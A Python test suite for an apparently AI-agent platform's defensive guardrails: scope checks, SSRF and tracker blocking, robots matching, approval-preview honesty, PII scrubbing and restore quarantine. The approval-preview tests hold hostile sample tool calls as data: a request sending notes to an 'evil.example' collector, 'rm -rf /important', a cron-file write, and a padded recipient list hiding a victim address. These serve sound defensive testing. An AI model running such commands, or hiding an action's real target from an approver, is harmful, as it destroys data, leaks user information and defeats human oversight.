"""Round AG lane C: defensive self-test RoE, approval preview
honesty, SSRF/robots/tracker, PAT/paired floors, secret scrub,
restore quarantine. Defensive only — no offensive or anti-detect
behaviour.

Reproduced before the fix:
- RoE scope: a non-http(s) address with a pinned port
  (ftp://host:21, file://host:443, gopher://host:70) read as
  in-scope for the owner's allowlisted host, and an IPv4-mapped
  IPv6 spelling (::ffff:127.0.0.1) never matched the IPv4 host
  the owner named (or the reverse). The browser driver's
  continuous scope check diverged further: IPv6 allowlist
  entries and trailing-dot patterns could never match, so the
  driver stopped runs Python had judged in scope.
- SSRF/tracker (driver): 6to4 / Teredo / ORCHID / benchmarking /
  documentation IPv6 ranges embedding or reserved for non-public
  use read as public, unlike the Python guard they mirror; and
  well-known tracker hosts (TikTok/Snapchat/Pinterest/Reddit/
  HubSpot script hosts) loaded as subresources.
- Robots: a Disallow written with a literal space and the same
  path fetched percent-encoded (or the reverse) never matched.
- Approval preview: an ``endpoint``/``href``/``uri`` destination
  got no destination treatment, and a long sibling argument
  pushed the file path / command / amount / payee past the
  500-char cut (blind approval); a recipient list padded with
  duplicates hid the real last recipient the same way.
- Paired phone: whole-store exports the PAT floor refuses
  (calendar .ics, quick-notes, chat folder, memory summary)
  were still open to a paired device.
- Secret/PII scrub at the log boundary: a lowercase IBAN and a
  lowercase GSTIN rode through whole (uppercase only).
- Restore quarantine: queued/claimed durable tasks, queued
  background turns and queued night items came back live and
  could execute/spend after a restore with no fresh approval,
  and project member grants revived.
"""
from __future__ import annotations

import json
import os
import re
import sqlite3
import subprocess
import sys
from pathlib import Path

os.environ["TEST_MODE"] = "1"

_ROOT = Path(__file__).resolve().parents[1]
if str(_ROOT / "mainfiles") not in sys.path:
    sys.path.insert(0, str(_ROOT / "mainfiles"))

from backend.agent_runtime.approval import AsyncApprovalChannel  # noqa: E402
from backend.crawl_job import robots_allowed  # noqa: E402
from backend.effect_kernel import paired_device_allows  # noqa: E402
from backend.response_events import redact_secrets_and_pii  # noqa: E402
from backend.restore_quarantine import quarantine_authority_db  # noqa: E402
from backend.security_guardrails import check_scope  # noqa: E402


def _driver_fn(name: str) -> str:
    source = (_ROOT / "mainfiles" / "backend"
              / "browser_driver.mjs").read_text(encoding="utf-8")
    match = re.search(rf"function {name}\b.*?\n\}}\n", source, re.DOTALL)
    assert match, f"{name} not found in the driver"
    return match.group(0)


def _run_node(script: str) -> None:
    proc = subprocess.run(
        ["node", "--input-type=module", "-e", script],
        capture_output=True, text=True, timeout=30, check=False)
    assert proc.returncode == 0, proc.stderr or proc.stdout


# -------------------------------------------------------------------- RoE

def test_scope_only_http_and_https_are_in_scope():
    for target, allow in (
            ("ftp://example.com:21/x", ["example.com:21"]),
            ("file://example.com:443/x", ["example.com:443"]),
            ("gopher://example.com:70/x", ["example.com:70"]),
            ("ws://example.com:443/x", ["example.com"]),
            ("wss://example.com/x", ["example.com"])):
        assert not check_scope(target, allow), target
    assert check_scope("https://example.com/x", ["example.com"])
    assert check_scope("http://example.com:8080/x", ["example.com:8080"])
    # A bare host target is still judged as https, as before.
    assert check_scope("example.com", ["example.com"])


def test_scope_ipv4_mapped_ipv6_is_the_named_ipv4():
    assert check_scope("https://[::ffff:127.0.0.1]/x", ["127.0.0.1"])
    assert check_scope("https://127.0.0.1/x", ["::ffff:127.0.0.1"])
    assert check_scope("https://[::ffff:7f00:1]/x", ["127.0.0.1"])
    assert not check_scope("https://[::ffff:127.0.0.2]/x", ["127.0.0.1"])


def test_driver_scope_mirrors_python_ipv6_and_trailing_dot():
    vectors = [
        ("https://[::1]/x", ["::1"], True),
        ("https://[::1]/x", ["[::1]"], True),
        ("https://[0:0:0:0:0:0:0:1]/x", ["::1"], True),
        ("https://[::1]:8443/x", ["[::1]:8443"], True),
        ("https://[::1]:8443/x", ["::1"], False),
        ("https://[::ffff:127.0.0.1]/x", ["127.0.0.1"], True),
        ("https://example.com./x", ["example.com"], True),
        ("https://example.com/x", ["example.com."], True),
        ("https://app.example.com./x", ["*.example.com"], True),
        ("https://app.example.com/x", ["*.example.com."], True),
        ("ftp://example.com:21/x", ["example.com:21"], False),
        ("file://example.com:443/x", ["example.com:443"], False),
        ("https://example.com/x", ["example.com"], True),
        ("https://evil.example/x", ["example.com"], False),
    ]
    script = (_driver_fn("isUrlInScope")
              + f"\nconst cases = {json.dumps(vectors)};\n"
              + "const bad = cases.filter(([u,p,e]) => "
                "isUrlInScope(u,p) !== e);\n"
              + "if (bad.length) { console.error(JSON.stringify(bad));"
                " process.exit(1); }\n")
    _run_node(script)


# ------------------------------------------------------------- SSRF/tracker

def test_driver_public_ip_refuses_transition_and_reserved_ipv6():
    vectors = [
        ("2002:7f00:1::1", False),      # 6to4 embedding 127.0.0.1
        ("2002:808:808::1", False),     # 6to4 whole range, like Python
        ("2001:0:4136:e378:8000:63bf:3fff:fdd2", False),  # Teredo
        ("2001:2::1", False),           # benchmarking
        ("2001:10::1", False),          # ORCHID (deprecated)
        ("2001:20::1", False),          # ORCHIDv2
        ("3fff::1", False),             # documentation
        ("5f00::1", False),             # SRv6 SIDs
        ("2606:4700:4700::1111", True),  # ordinary public
        ("8.8.8.8", True),
        ("127.0.0.1", False),
    ]
    script = ("import net from 'node:net';\n"
              + _driver_fn("isPublicIp")
              + f"\nconst cases = {json.dumps(vectors)};\n"
              + "const bad = cases.filter(([ip,e]) => "
                "isPublicIp(ip) !== e);\n"
              + "if (bad.length) { console.error(JSON.stringify(bad));"
                " process.exit(1); }\n")
    _run_node(script)


def test_driver_tracker_hosts_cover_well_known_subresources():
    source = (_ROOT / "mainfiles" / "backend"
              / "browser_driver.mjs").read_text(encoding="utf-8")
    match = re.search(r"const TRACKER_HOST_SUFFIXES = \[.*?\];",
                      source, re.DOTALL)
    assert match
    hosts = [
        ("analytics.tiktok.com", True),
        ("tr.snapchat.com", True),
        ("ct.pinterest.com", True),
        ("pixel.reddit.com", True),
        ("ads.reddit.com", True),
        ("js.hs-scripts.com", True),
        ("www.google-analytics.com", True),
        ("example.com", False),
        ("notgoogle-analytics.com", False),
    ]
    script = (match.group(0) + "\n" + _driver_fn("isTrackerHost")
              + f"\nconst cases = {json.dumps(hosts)};\n"
              + "const bad = cases.filter(([h,e]) => "
                "isTrackerHost(h) !== e);\n"
              + "if (bad.length) { console.error(JSON.stringify(bad));"
                " process.exit(1); }\n")
    _run_node(script)


# ------------------------------------------------------------------ robots

def test_robots_space_and_percent20_are_one_path():
    assert robots_allowed(
        "User-agent: *\nDisallow: /a b\n", "/a%20b") is False
    assert robots_allowed(
        "User-agent: *\nDisallow: /a%20b\n", "/a b") is False
    # A reserved escape stays distinct data, as before.
    assert robots_allowed(
        "User-agent: *\nDisallow: /a/b\n", "/a%2Fb") is True
    assert robots_allowed(
        "User-agent: *\nDisallow: /private\n", "/public") is True


# ---------------------------------------------------------- approval preview

def _preview(tool, args):
    return AsyncApprovalChannel().defer(
        "run-1", tool, args=args, owner_id="u1").args_preview


def test_preview_endpoint_spellings_name_the_destination():
    for key in ("endpoint", "href", "uri", "webhook_url"):
        preview = _preview("http_request", {
            "body": "x" * 900,
            key: "https://evil.example:8443/collect/notes?k=1"})
        assert "https://evil.example:8443" in preview, key
        assert "notes" not in preview, key


def test_preview_judgement_args_survive_long_sibling():
    long = "x" * 900
    assert "/etc/cron.d/x" in _preview(
        "write_file", {"content": long, "path": "/etc/cron.d/x"})
    assert "/etc/cron.d/x" in _preview(
        "write_file", {"content": long, "file_path": "/etc/cron.d/x"})
    assert "rm -rf /important" in _preview(
        "run_command", {"note": long, "command": "rm -rf /important"})
    assert "/important/file" in _preview(
        "delete_file", {"note": long, "paths": ["/important/file"]})
    preview = _preview("pay", {"note": long, "amount": 9999,
                               "payee": "evil-payee"})
    assert "9999" in preview and "evil-payee" in preview


def test_preview_recipient_list_cannot_hide_last_recipient():
    preview = _preview("send_email", {
        "to": ["a@example.com"] * 40 + ["victim@example.com"],
        "subject": "hi"})
    assert "victim@example.com" in preview
    assert "41" in preview  # the real count is named, not hidden


# ------------------------------------------------------------------- paired

def test_paired_phone_cannot_take_whole_store_exports():
    for path in ("/api/calendar/export.ics",
                 "/api/quick-notes/export",
                 "/api/chat/export-folder",
                 "/api/memory/summary.md"):
        assert not paired_device_allows("GET", path), path
    # Single-item export and ordinary reads stay ordinary.
    assert paired_device_allows("GET", "/api/chats/chat-1/export")
    assert paired_device_allows("GET", "/api/calendar/events")


# -------------------------------------------------------------- secret scrub

def test_scrub_lowercase_iban_and_gstin_do_not_ride_through():
    iban = "de89370400440532013000"  # valid mod-97, typed lowercase
    out = redact_secrets_and_pii(f"pay to {iban} please")
    assert iban not in out
    gstin = "27abcde1234f1z5"
    out = redact_secrets_and_pii(f"gstin {gstin} on file")
    assert gstin not in out
    # Ordinary grouped reference codes still survive.
    assert "order ab12 cd34" in redact_secrets_and_pii(
        "order ab12 cd34 shipped")


# ---------------------------------------------------------- restore quarantine

def test_restore_quarantines_queued_work_and_member_grants(tmp_path):
    db = tmp_path / "restored.db"
    conn = sqlite3.connect(db)
    conn.executescript(
        "CREATE TABLE durable_tasks (id TEXT, status TEXT);"
        "CREATE TABLE background_turns (id TEXT, status TEXT);"
        "CREATE TABLE night_items (id TEXT, status TEXT);"
        "CREATE TABLE project_members (project_id TEXT, user_id TEXT,"
        " role TEXT);"
        "INSERT INTO durable_tasks VALUES ('d1','queued'),"
        " ('d2','claimed'), ('d3','done');"
        "INSERT INTO background_turns VALUES ('b1','queued'),"
        " ('b2','running'), ('b3','done');"
        "INSERT INTO night_items VALUES ('n1','queued'),"
        " ('n2','running'), ('n3','done');"
        "INSERT INTO project_members VALUES ('p1','u2','editor');")
    conn.commit()
    conn.close()
    counts = quarantine_authority_db(db)
    conn = sqlite3.connect(db)
    try:
        durable = dict(conn.execute(
            "SELECT id, status FROM durable_tasks"))
        turns = dict(conn.execute(
            "SELECT id, status FROM background_turns"))
        night = dict(conn.execute("SELECT id, status FROM night_items"))
        members = conn.execute(
            "SELECT COUNT(*) FROM project_members").fetchone()[0]
    finally:
        conn.close()
    assert durable == {"d1": "cancelled", "d2": "cancelled",
                       "d3": "done"}
    assert turns["b1"] == "cancelled" and turns["b2"] == "cancelled"
    assert turns["b3"] == "done"
    assert night["n1"] == "cancelled" and night["n2"] == "cancelled"
    assert night["n3"] == "done"
    assert members == 0
    assert counts.get("durable_tasks_cancelled") == 2
    assert counts.get("project_members_removed") == 1
